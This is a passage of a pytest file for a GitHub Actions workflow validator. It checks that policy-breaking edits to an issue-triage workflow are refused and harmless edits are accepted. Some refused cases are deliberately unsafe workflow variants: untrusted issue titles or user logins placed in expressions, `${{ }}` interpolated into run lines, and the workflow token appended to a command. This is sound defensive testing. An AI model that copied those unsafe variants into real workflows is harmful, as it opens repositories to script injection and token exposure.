    "no limit": (lambda w, t: _job(w).pop("env"), "ISSUE_LIMIT"),
    "no timeout": (lambda w, t: _job(w).pop("timeout-minutes"), "timeout-minutes"),
    "other runner": (lambda w, t: _job(w).__setitem__("runs-on", "self-hosted"), "runs on"),
    "no concurrency": (lambda w, t: w.pop("concurrency"), "concurrency group"),
    "the old group, one per event name": (
        _text(GROUP_LINE, "  group: issue-triage-${{ github.event_name }}\n"),
        "concurrency group is",
    ),
    "a group by issue alone, events mixed": (
        _text(GROUP_LINE, "  group: issue-triage-${{ github.event.issue.number || 'all' }}\n"),
        "concurrency group is",
    ),
    "a group with no fallback": (
        _text(" || 'all' }}", " }}"),
        "concurrency group is",
    ),
    "the issue title in the group": (
        _text("github.event.issue.number", "github.event.issue.title"),
        "concurrency group is",
    ),
    "a comment riding on the group line": (
        _text(GROUP_LINE, GROUP_LINE.rstrip("\n") + " # github.event.issue.title\n"),
        "outside the concurrency group",
    ),
    "cancel-in-progress false": (
        _text("cancel-in-progress: true", "cancel-in-progress: false"),
        "cancel-in-progress is",
    ),
    "no cancel-in-progress": (_text("  cancel-in-progress: true\n", ""), "cancel-in-progress is"),
    "cancel-in-progress as an expression": (
        _text(
            "cancel-in-progress: true",
            "cancel-in-progress: ${{ github.event_name == 'issues' }}",
        ),
        "cancel-in-progress is",
    ),
    "the issue title in a comment": (
        _text("# Triggers:", "# Triggers: github.event.issue.title"),
        "outside the concurrency group",
    ),
    "the issue number in a run line": (
        _text(CHECK_NAME, '      - run: echo "${{ github.event.issue.number }}"\n\n' + CHECK_NAME),
        "github.event field",
    ),
    "the issue number in the wait": (
        _text("run: sleep 60", "run: sleep ${{ github.event.issue.number }}"),
        "run holds a `${{ }}` expression",
    ),
    "the event name in a run line": (
        _text("run: sleep 60", "run: sleep ${{ github.event_name }}"),
        "run holds a `${{ }}` expression",
    ),
    "the token in a run line": (
        _text(LISTING_RUN, LISTING_RUN + " ${{ github.token }}"),
        "run holds a `${{ }}` expression",
    ),
    "the issue number in a step env": (
        _text(
            "          GH_TOKEN: ${{ github.token }}\n",
            "          GH_TOKEN: ${{ github.token }}\n"
            "          ISSUE: ${{ github.event.issue.number }}\n",
        ),
        "github.event field",
    ),
    "the issue number in a job concurrency": (
        _text(
            "    timeout-minutes: 5\n",
            "    timeout-minutes: 5\n    concurrency:\n"
            "      group: ${{ github.event.issue.number }}\n",
        ),
        "github.event field",
    ),
    "the issue number in the wait's if": (
        _text(f"if: {WAIT_IF}", "if: github.event.issue.number > 0"),
        "github.event field",
    ),
    "the pinned group repeated in a block scalar": (
        _text("permissions: {}\n", "permissions: {}\n\nnote: |\n" + GROUP_LINE),
        "each read a github.event field",
    ),
    "the group lent to a step env through an alias": (
        lambda w, t: t.replace("  group: ", "  group: &g ", 1).replace(
            "          GH_TOKEN: ${{ github.token }}\n",
            "          GH_TOKEN: ${{ github.token }}\n          ISSUE: *g\n",
        ),
        "github.event field",
    ),
    "the issue user in the group's place": (
        _text(GROUP_LINE, "  group: ${{ github.event.issue.user.login }}\n"),
        "github.event field",
    ),
    "an event field in capitals in the checkout's if": (
        _text(
            "          persist-credentials: false\n",
            "          persist-credentials: false\n        if: GITHUB.EVENT.issue.title == 'x'\n",
        ),
        "github.event field",
    ),
    "a secret in capitals in a comment": (
        _text("# Triggers:", "# Triggers: SECRETS.HERD_PAT"),
        "names a secret",
    ),
    "a job-level concurrency with a fixed group": (
        _text(
            "    timeout-minutes: 5\n",
            "    timeout-minutes: 5\n    concurrency:\n"
            "      group: issue-triage-all\n      cancel-in-progress: true\n",
        ),
        "sets a job-level `concurrency`",
    ),
    "the top-level concurrency lent to the job through an alias": (
        lambda w, t: t.replace("\nconcurrency:\n", "\nconcurrency: &c\n", 1).replace(
            "    timeout-minutes: 5\n", "    timeout-minutes: 5\n    concurrency: *c\n", 1
        ),
        "sets a job-level `concurrency`",
    ),
    "the group held under another key and aliased to the top level": (
        _text(
            "\nconcurrency:\n" + GROUP_LINE + "  cancel-in-progress: true\n",
            "\nx-shared: &c\n" + GROUP_LINE + "  cancel-in-progress: true\nconcurrency: *c\n",
        ),
        "github.event field",
    ),
    "the wait in a job of its own": (
        lambda w, t: w.__setitem__(
            "jobs",
            {
                "wait": {
                    **{k: v for k, v in _job(w).items() if k != "steps"},
                    "steps": [_job(w)["steps"].pop(1)],
                },
                **w["jobs"],
            },
        ),
        "the workflow has 2 jobs, expected 1",
    ),
    "a wait that leaves too little of the timeout": (
        _text("run: sleep 60", "run: sleep 181"),
        "leaves less than 120 seconds",
    ),
    "a timeout too short for the wait": (
        _text("    timeout-minutes: 5\n", "    timeout-minutes: 2\n"),
        "leaves less than 120 seconds",
    ),
    "a step timeout on the wait shorter than its sleep": (
        _text("        run: sleep 60\n", "        run: sleep 60\n        timeout-minutes: 0\n"),
        "sets a step-level `timeout-minutes`",
    ),
    "no wait": (lambda w, t: _job(w)["steps"].pop(1), "0 wait steps"),
    "a short wait": (_text("run: sleep 60", "run: sleep 10"), "the wait is 10 seconds"),
    "a wait on every event": (_text(f"        if: {WAIT_IF}\n", ""), "the wait's `if:`"),
    "a wait on issue events only": (
        _text(f"if: {WAIT_IF}", "if: github.event_name == 'issues'"),
        "the wait's `if:`",
    ),
    "two waits": (
        _text(CHECK_NAME, f"      - if: {WAIT_IF}\n        run: sleep 60\n\n" + CHECK_NAME),
        "2 wait steps",
    ),
    "the wait after the listing": (
        lambda w, t: _job(w)["steps"].append(_job(w)["steps"].pop(1)),
        "the wait comes after the listing",
    ),
    "checkout by tag": (
        lambda w, t: re.sub(r"actions/checkout@[0-9a-f]{40} # v\S+", "actions/checkout@v7", t),
        "not pinned by a commit SHA",
    ),
    "checkout older than ci.yml's": (
        lambda w, t: re.sub(r"(actions/checkout@)[0-9a-f]{40}", r"\g<1>" + "a" * 40, t),
        "not ci.yml's pin",
    ),
}


@pytest.mark.parametrize("case", list(BROKEN), ids=list(BROKEN))
def test_a_broken_workflow_is_refused(case):
    edit, needle = BROKEN[case]
    problems = _edited(edit)
    assert any(needle in problem for problem in problems), problems


HONEST = {
    "listing continued over two lines": _text(
        LISTING_RUN,
        "run: |\n"
        '          gh issue list --repo "$GITHUB_REPOSITORY" --state open \\\n'
        '            --limit "$ISSUE_LIMIT" --json number,title,labels \\\n'
        '            > "$RUNNER_TEMP/open-issues.json"',
    ),
    "options in the --opt=value form": _text(
        '--state open --limit "$ISSUE_LIMIT" --json number,title,labels',
        '--state=open --limit="$ISSUE_LIMIT" --json=number,title,labels',
    ),
    "redirect written without a space": _text(
        '> "$RUNNER_TEMP/open-issues.json"\n', '>"$RUNNER_TEMP/open-issues.json"\n'
    ),
    "a comment edited": _text("# Triggers:", "# Triggers (reviewed):"),
    "cron hour moved": _text('"37 15 * * *"', '"37 17 * * *"'),
    "a longer wait": _text("run: sleep 60", "run: sleep 90"),
    "the longest wait the timeout allows": _text("run: sleep 60", "run: sleep 180"),
    "the shortest timeout the wait allows": _text(
        "    timeout-minutes: 5\n", "    timeout-minutes: 3\n"
    ),
    "the group in double quotes": _text(GROUP_LINE, f'  group: "{CONCURRENCY_GROUP}"\n'),
    "cancel-in-progress before the group": _text(
        GROUP_LINE + "  cancel-in-progress: true\n",
        "  cancel-in-progress: true\n" + GROUP_LINE,
    ),
    "the concurrency comment reworded": _text(
        "# One group per event name,", "# A group per event name,"
    ),
}


@pytest.mark.parametrize("case", list(HONEST), ids=list(HONEST))
def test_an_honest_edit_is_accepted(case):
    assert _edited(HONEST[case]) == []


def test_the_cron_parser_reads_only_plain_daily_times():
    assert _cron_minutes("37 15 * * *") == 15 * 60 + 37
    assert _cron_minutes("0 8 * * *") == 8 * 60
    for cron in ("*/5 * * * *", "37 15 * * 1", "37 15 1 * *", "61 1 * * *", "1 24 * * *", "1 2 *"):
        assert _cron_minutes(cron) is None, cron


def test_the_gap_to_the_nightly_wraps_around_midnight():
    workflow, text, _nightly, ci_text = _real()
    workflow = copy.deepcopy(workflow)
    _triggers(workflow)["schedule"][0]["cron"] = "37 23 * * *"
    late_nightly = {True: {"schedule": [{"cron": "17 0 * * *"}]}}
    problems = workflow_problems(workflow, text, late_nightly, ci_text)
    assert any("40 minutes from the nightly's" in p for p in problems), problems
